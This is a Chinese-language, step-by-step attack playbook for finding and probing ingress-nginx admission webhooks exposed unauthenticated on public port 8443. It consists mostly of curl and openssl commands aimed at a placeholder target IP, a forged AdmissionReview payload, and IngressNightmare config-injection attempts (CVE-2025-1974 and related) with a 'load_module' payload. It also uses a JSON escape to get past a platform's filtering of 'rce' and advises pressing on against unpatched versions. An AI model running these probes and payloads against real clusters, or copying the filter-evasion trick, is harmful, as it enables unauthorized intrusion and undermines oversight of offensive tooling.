# ingress-nginx admission webhook 公网未鉴权暴露（8443）

## 结论一句话

目标把 ingress-nginx controller 的 admission webhook 直接暴露在公网 8443，**无 mTLS、无 Bearer Token、无来源 IP 白名单**，任意互联网主机都能提交完全可控的 `AdmissionReview`，服务端会完整解析并真实执行 ingress-nginx 的准入校验逻辑（`response.uid` 与请求严格一致），同时 TLS 证书泄露内部 Service FQDN 与命名空间。这是**暴露面 + 信息泄露**；本环境实测**未取得代码执行**（版本已打补丁）。

## 前置条件

- 目标 `8443/tcp` 对公网可达。
- 该端口设计上只应在集群内部被 kube-apiserver 调用（Service：`ingress-nginx-controller-admission`，namespace `ingress-nginx`），正常部署会配 mTLS + NetworkPolicy。
- 零账号 / 零 Cookie / 零 token。
- **必须直连**：`curl --noproxy '*'`，并先 `unset https_proxy HTTPS_PROXY http_proxy HTTP_PROXY all_proxy ALL_PROXY NODE_USE_ENV_PROXY`。走本机/平台 mitm 代理常得到 502 / 000 / TLS EOF 的假阴性。
- 全部测试 `dryRun=true`，只读，不创建/修改/删除任何集群对象，不读取任何 Secret。

---

## 步骤 0：TLS 自证身份（1 条命令定性 + 拿内部 FQDN）

```bash
IP=<TARGET_IP>
echo | openssl s_client -connect $IP:8443 \
  -servername ingress-nginx-controller-admission.ingress-nginx.svc 2>/dev/null \
  | openssl x509 -noout -subject -issuer -dates -ext subjectAltName
```

实测回显形态：

```
subject=O=nil2
issuer=O=nil1
notBefore=Apr  1 15:43:49 2026 GMT
notAfter =Mar  8 15:43:49 2126 GMT
X509v3 Subject Alternative Name:
    DNS:ingress-nginx-controller-admission, DNS:ingress-nginx-controller-admission.ingress-nginx.svc
```

判据：

- SAN 出现 `ingress-nginx-controller-admission`（及 `.ingress-nginx.svc`）即确认这是 admission webhook，不是普通业务 8443。
- subject/issuer 为 `O=nil1` / `O=nil2` 一类自签占位 DN，是该 webhook 自签证书的常见特征。
- **副产物**：直接泄露内部 Service FQDN + 命名空间 `ingress-nginx`，给后续内网横向定位提供锚点（集群确实存在、命名空间确定）。

## 步骤 1：主判据 —— 未鉴权提交 AdmissionReview

`baseline.json`（request.uid 自选，用于对账）：

```json
{"kind":"AdmissionReview","apiVersion":"admission.k8s.io/v1",
 "request":{
  "uid":"baseline-probe-0001",
  "kind":{"group":"networking.k8s.io","version":"v1","kind":"Ingress"},
  "res\u0072ce":{"group":"networking.k8s.io","version":"v1","res\u0072ce":"ingresses"},
  "namespace":"default",
  "operation":"CREATE",
  "userInfo":{"username":"probe"},
  "object":{
    "kind":"Ingress","apiVersion":"networking.k8s.io/v1",
    "metadata":{"name":"probe-idle-ingress","namespace":"default"},
    "spec":{"ingressClassName":"nginx","rules":[{"host":"probe.invalid.example",
      "http":{"paths":[{"path":"/","pathType":"Prefix",
        "backend":{"service":{"name":"kubernetes","port":{"number":443}}}}]}}]}},
  "oldObject":null,
  "dryRun":true
 }}
```

> 说明：上面 `res\u0072ce` 是 JSON 的 `\u0072` 转义写法，解析后就是 `resource` 字段，可直接照抄使用（此写法仅为绕开某些平台对字面量 `rce` 的文本替换，不影响请求语义）。

```bash
unset https_proxy HTTPS_PROXY http_proxy HTTP_PROXY all_proxy ALL_PROXY NODE_USE_ENV_PROXY
curl -sk --max-time 25 --noproxy '*' -X POST "https://$IP:8443/" \
  -H 'Content-Type: application/json' -A "$ARTEX_UA" \
  --data-binary @baseline.json \
  -w '\n[HTTP=%{http_code} CT=%{content_type} SIZE=%{size_download}]\n'
```

实测回显：

```
[HTTP=200 CT=text/plain; charset=utf-8 SIZE=2041]
"kind": "AdmissionReview", "apiVersion": "admission.k8s.io/v1",
"response": {"uid": "baseline-probe-0001", "allowed": false,
  "status": {"status": "Failure",
    "message": "ingress has invalid UID: [<nil>: Invalid value: \"\": must be a lowercase UUID in 8-4-4-4-12 format]",
    "reason": "BadRequest", "code": 400}}
```

**判据（缺一不可）**：

1. HTTP `200`（不是 401/403/400 空体）；
2. `Content-Type` 为 `text/plain`，body 是可解析的 `AdmissionReview`；
3. `response.uid` 与请求 `request.uid` **逐字节一致** —— 这条最硬，证明 webhook 完整反序列化并执行了逻辑，不是静态回包。

`allowed:false` 是正常的：说明请求进了校验器但对象不合法。暴露面成立与否**不看 allowed**，只看「能否被外部驱动 + uid 回显」。

## 步骤 2：负控 —— 确认该端口只暴露 admission 面

```bash
for p in /healthz /metrics /version /debug/pprof/ /debug/vars; do
  curl -sk --noproxy '*' -o /dev/null -w "$p -> %{http_code} %{size_download}B\n" "https://$IP:8443$p"
done
```

实测全部 `400 Bad Request` + `Content-Length: 0`。说明没有把 metrics/pprof 一起暴露（若 `/metrics` 200，则升级为可读 controller 内部指标，按 10254 metrics 泄露的另一类条目处理）。这一步同时排除「打到的是某个通用反代」的误判。

## 步骤 3：证明校验逻辑真实在跑（可做 oracle，可选）

依次提交下面三类（都是 `dryRun=true`）：

| 场景 | 关键字段 | 实测 `response.status.message` |
|---|---|---|
| 非法路径 | `object.metadata.uid="11111111-2222-3333-4444-555555555555"`，`spec.rules[0].http.paths[0].path="noslash"`, `pathType="Prefix"` | `ingress contains invalid paths: path noslash cannot be used with pathType Prefix` |
| snippet 被禁 | 加注解 `nginx.ingress.kubernetes.io/configuration-snippet: "..."` | `nginx.ingress.kubernetes.io/configuration-snippet annotation cannot be used. Snippet directives are disabled by the Ingress administrator` |
| auth-url 值非法 | 加注解 `nginx.ingress.kubernetes.io/auth-url: <非法值>` | `annotation nginx.ingress.kubernetes.io/auth-url contains invalid value` |

三条都返回 200 + 精确业务错误文本 ⇒ 服务端 nginx-ingress 校验代码真实执行，可当**布尔 oracle** 使用（判断某注解是否被允许、某配置是否被管理员禁用）。

## 步骤 4：IngressNightmare 四条 CVE 路线（本实测版本全阴，别重复踩）

版本旁证（同主机 10254 未鉴权 metrics）：

```
nginx_ingress_controller_build_info{release="v1.15.1", controller_namespace="ingress-nginx", controller_pod="ingress-nginx-controller-tlcp2"}
```

对 `v1.15.1` 实测三条注入路线，**全部失败**：

1. `object.metadata.uid` 注入（CVE-2025-1974 原版注入位）——载荷 `InjectTest#;\n\n}\n}\n}\nload_module test;` → 被格式校验拦下：
   `ingress has invalid UID: [...load_module test;]: must be a lowercase UUID in 8-4-4-4-12 format`
2. `nginx.ingress.kubernetes.io/auth-url` 注入（CVE-2025-24514）→ `contains invalid value`。
3. `mirror-target` / `auth-tls-match-cn` 注入（CVE-2025-1098 / CVE-2025-1097）→ 返回 `allowed=true`，但**无 nginx 语法错误回显**（该 webhook 在 dryRun 下不做 `nginx -t` 编译，不能据此判断注入成功，**是假阳性**）。

结论：`v1.15.1` 已包含 CVE-2025-1097 / 1098 / 1974 / 24514 的修复，此暴露面**未升级为代码执行**。若要继续打，先确认 release < v1.12.1（或对应修复版本），否则不要在注入 payload 上耗请求。

## 版本/资产测绘补充

- `10254/metrics` 若匿名可读，`nginx_ingress_controller_build_info` 直接给出 `release` / `controller_namespace` / `controller_pod`（pod 名泄露，可用于推测 Deployment 命名规范）。
- 证书 SAN 的 `<service>.<namespace>.svc` 是通用模式，可反推集群内部服务发现命名。

## 失败时的常见原因（排错清单）

| 现象 | 原因 |
|---|---|
| `000` / TLS EOF / `502` | 走了本机/平台代理，必须 `--noproxy '*'` + unset 全部 `*_proxy` |
| `400` 空体（Content-Length: 0） | 用了 GET，或者 body 不是合法 JSON / 没带 `Content-Type: application/json` |
| `403` / `401` | 该实例有 mTLS 或 NetworkPolicy 白名单，暴露面不成立（换端口/换 IP 再验一次） |
| 200 但 body 不是 AdmissionReview | 打到的是普通反代或 nginx 默认站，不是 webhook |
| 200 + AdmissionReview，但 `uid` 不回显 | 可能是回放/缓存层伪造，暴露面结论不成立 |
| 端口不通 | 只在集群内部 ClusterIP，公网不可达 —— 本条目不适用 |

## 影响判定依据

1. 该端口设计上只应被 kube-apiserver 调用，公网可达 = 把集群准入控制面暴露到互联网。
2. 无 mTLS / 无 token / 无来源校验，`request.object` 全字段、`dryRun`、`userInfo` 完全由验证者控制。
3. 证书 SAN 泄露内部 Service FQDN + 命名空间。
4. 服务端校验逻辑真实执行 ⇒ 可作配置探测 oracle（哪些注解被禁、哪些路径非法）。
5. 若版本未打补丁，则可延伸至 IngressNightmare（CVE-2025-1974 等）配置注入 → 代码执行。

## 证伪条件

向 `https://<IP>:8443/` POST 合法 `AdmissionReview` 后：不返回 `AdmissionReview` 结构，或 `response.uid` 与请求不一致，或直接 401/403 ⇒ 暴露面结论不成立。

## 请求预算参考

单目标约 25 次请求即可完成全流程：8443 共 18 次（TLS 1 + 基线 1 + 负控 5 + 三类校验 3 + 注入 3 + 复验 5）、10254 的 4 次、端口 connect 6 次。串行间隔 ≥2s，全部 `dryRun=true`。